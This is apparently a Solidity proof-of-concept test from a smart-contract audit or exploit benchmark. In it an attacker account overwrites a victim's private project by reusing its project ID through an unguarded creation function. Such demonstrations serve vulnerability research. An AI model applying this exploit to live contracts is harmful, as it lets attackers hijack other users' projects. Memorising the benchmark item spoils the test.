// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = address(0xA11CE);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("alice-private-project");
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";

        vm.prank(alice);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, prop, workerAddress, url
        );
        assertTrue(reqId != bytes32(0), "setup failed");

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pid,
            "recParam",
            "https://example.com"
        );

        vm.prank(bob);
        bool ok = _bypass("overwriteExistingProject", address(blueprint), data);
        assertTrue(ok, "overwrite failed");
    }
}
